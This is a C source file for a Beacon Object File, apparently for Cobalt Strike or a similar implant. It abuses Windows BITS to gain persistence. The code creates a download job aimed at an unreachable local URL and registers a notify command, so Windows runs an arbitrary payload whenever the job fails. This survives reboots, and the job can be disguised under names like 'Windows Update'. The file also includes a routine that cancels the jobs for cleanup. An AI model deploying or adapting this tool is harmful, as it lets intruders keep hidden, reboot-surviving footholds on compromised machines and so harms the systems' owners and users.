/*
 * bof-bitsjob [command] [jobname] [remove]
 *
 * Create a BITS transfer job that runs a command when it completes or fails
 * (IBackgroundCopyJob2::SetNotifyCmdLine).  BITS survives reboots and runs the
 * notification as the job owner; this is the standard BITS persistence
 * primitive without bitsadmin.exe.
 *
 *   bitsjob "C:\\Windows\\Temp\\payload.exe" "Windows Update"
 *   bitsjob "" "" remove            cancel jobs named "Windows Update"
 *
 * remove cancels jobs whose display name matches <jobname> (all BITS jobs
 * whose name starts with "BOF" when the name is omitted).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include <bits.h>

/* Local copies; DEFINE_GUID leaves external symbols in C unless INITGUID. */
static const GUID BOF_CLSID_BackgroundCopyManager =
    {0x4991d34b,0x80a1,0x4291,{0x83,0xb6,0x33,0x28,0x36,0x6b,0x90,0x97}};
static const GUID BOF_IID_BackgroundCopyManager =
    {0x5ce34c0d,0x0dc9,0x4c1f,{0x89,0x7c,0xda,0xa1,0xb7,0x8c,0xee,0x7c}};
static const GUID BOF_IID_BackgroundCopyJob2 =
    {0x54b50739,0x686f,0x45eb,{0x9d,0xff,0xd6,0xa9,0xa0,0xfa,0xa9,0xaf}};

static int remove_jobs(IBackgroundCopyManager *mgr, const char *name)
{
    IEnumBackgroundCopyJobs *en = NULL;
    HRESULT hr;
    int removed = 0;

    hr = mgr->lpVtbl->EnumJobs(mgr, 0, &en);
    if (hr < 0 || !en) {
        bof_error_hresult("IBackgroundCopyManager::EnumJobs", hr,
                          "cannot enumerate BITS jobs");
        return -1;
    }
    for (;;) {
        IBackgroundCopyJob *job = NULL;
        ULONG fetched = 0;
        LPWSTR disp = NULL;

        hr = en->lpVtbl->Next(en, 1, &job, &fetched);
        if (hr < 0 || fetched == 0 || !job) break;
        if (job->lpVtbl->GetDisplayName(job, &disp) >= 0 && disp) {
            char adisp[256];
            bof_w2a(disp, adisp, sizeof(adisp));
            if ((name && name[0] && bof_stricmp(adisp, name) == 0) ||
                (!name || !name[0] || bof_strncmp(adisp, "BOF", 3) == 0)) {
                if (job->lpVtbl->Cancel(job) >= 0) {
                    BeaconPrintf(CALLBACK_OUTPUT, "[+] cancelled job '%s'\n", adisp);
                    removed++;
                } else {
                    bof_error_hresult("IBackgroundCopyJob::Cancel", hr,
                                      "the job could not be cancelled");
                    bof_error_context("job", adisp);
                }
            }
            OLE32$CoTaskMemFree(disp);
        }
        job->lpVtbl->Release(job);
    }
    en->lpVtbl->Release(en);
    return removed;
}

void go(char *args, int alen)
{
    datap parser;
    char *cmd = NULL, *jname = NULL;
    int clen = 0, jlen = 0, remove = 0;
    wchar_t wcmd[2048], wname[256], wurl[256], wlocal[MAX_PATH];
    IBackgroundCopyManager *mgr = NULL;
    IBackgroundCopyJob *job = NULL;
    IBackgroundCopyJob2 *job2 = NULL;
    GUID jobid;
    HRESULT hr;
    int co = 0;

    BeaconDataParse(&parser, args, alen);
    cmd = BeaconDataExtract(&parser, &clen);
    jname = BeaconDataExtract(&parser, &jlen);
    remove = BeaconDataInt(&parser);
    if (!jname || !jname[0]) jname = "BOF Update";

    hr = OLE32$CoInitializeEx(NULL, 0x2 /* COINIT_APARTMENTTHREADED */);
    if (hr >= 0) co = 1;
    else if (hr != (HRESULT)0x80010106L) {
        bof_error_hresult("CoInitializeEx", hr, "COM is unavailable");
        return;
    }

    hr = OLE32$CoCreateInstance(&BOF_CLSID_BackgroundCopyManager, NULL,
                                0x4 /* CLSCTX_LOCAL_SERVER */,
                                &BOF_IID_BackgroundCopyManager, (void **)&mgr);
    if (hr < 0 || !mgr) {
        bof_error_hresult("CoCreateInstance(BackgroundCopyManager)", hr,
                          "the BITS service is not available");
        goto done;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ BITS job ================\n");

    if (remove) {
        int n = remove_jobs(mgr, (jname && bof_strcmp(jname, "BOF Update") == 0)
                                   ? NULL : jname);
        if (n >= 0)
            BeaconPrintf(CALLBACK_OUTPUT, "[*] %d job(s) cancelled\n", n);
        goto done;
    }

    if (!cmd || !cmd[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: bitsjob <command> [jobname] [remove]\n");
        goto done;
    }

    bof_a2w(jname, wname, 256);
    bof_a2w(cmd, wcmd, 2048);
    bof_a2w("http://127.0.0.1:1/bof", wurl, 256);
    {
        wchar_t wtmp[MAX_PATH];
        char tmp[MAX_PATH];
        KERNEL32$GetTempPathA(sizeof(tmp), tmp);
        bof_strncat(tmp, "bof_bits.tmp", sizeof(tmp) - bof_strlen(tmp) - 1);
        bof_a2w(tmp, wtmp, MAX_PATH);
        bof_wcscpy(wlocal, wtmp);
    }

    bof_memzero(&jobid, sizeof(jobid));
    hr = mgr->lpVtbl->CreateJob(mgr, wname, BG_JOB_TYPE_DOWNLOAD, &jobid, &job);
    if (hr < 0 || !job) {
        bof_error_hresult("IBackgroundCopyManager::CreateJob", hr,
                          "cannot create the transfer job");
        goto done;
    }
    hr = job->lpVtbl->QueryInterface(job, &BOF_IID_BackgroundCopyJob2,
                                     (void **)&job2);
    if (hr < 0 || !job2) {
        bof_error_hresult("QueryInterface(IBackgroundCopyJob2)", hr,
                          "this BITS version does not expose notification command lines");
        goto done;
    }

    hr = job2->lpVtbl->SetNotifyCmdLine(job2, wcmd, NULL);
    if (hr < 0) {
        bof_error_hresult("IBackgroundCopyJob2::SetNotifyCmdLine", hr,
                          "the command line was rejected");
        bof_error_context("command", cmd);
        goto done;
    }
    job2->lpVtbl->SetNotifyFlags(job2, BG_NOTIFY_JOB_TRANSFERRED | BG_NOTIFY_JOB_ERROR);

    hr = job->lpVtbl->AddFile(job, wurl, wlocal);
    if (hr < 0) {
        bof_error_hresult("IBackgroundCopyJob::AddFile", hr,
                          "the placeholder transfer could not be added");
        goto done;
    }
    hr = job->lpVtbl->Resume(job);
    if (hr < 0) {
        bof_error_hresult("IBackgroundCopyJob::Resume", hr,
                          "the job was created but not resumed");
        goto done;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] job '%s' created\n", jname);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] notify command: %s\n", cmd);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] job GUID: {%08lx-%04x-%04x-%02x%02x-%02x%02x%02x%02x%02x%02x}\n",
                 (unsigned long)jobid.Data1, jobid.Data2, jobid.Data3,
                 jobid.Data4[0], jobid.Data4[1], jobid.Data4[2], jobid.Data4[3],
                 jobid.Data4[4], jobid.Data4[5], jobid.Data4[6], jobid.Data4[7]);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] BITS runs the command when the transfer completes or errors\n");

done:
    if (job2) job2->lpVtbl->Release(job2);
    if (job) job->lpVtbl->Release(job);
    if (mgr) mgr->lpVtbl->Release(mgr);
    if (co) OLE32$CoUninitialize();
}
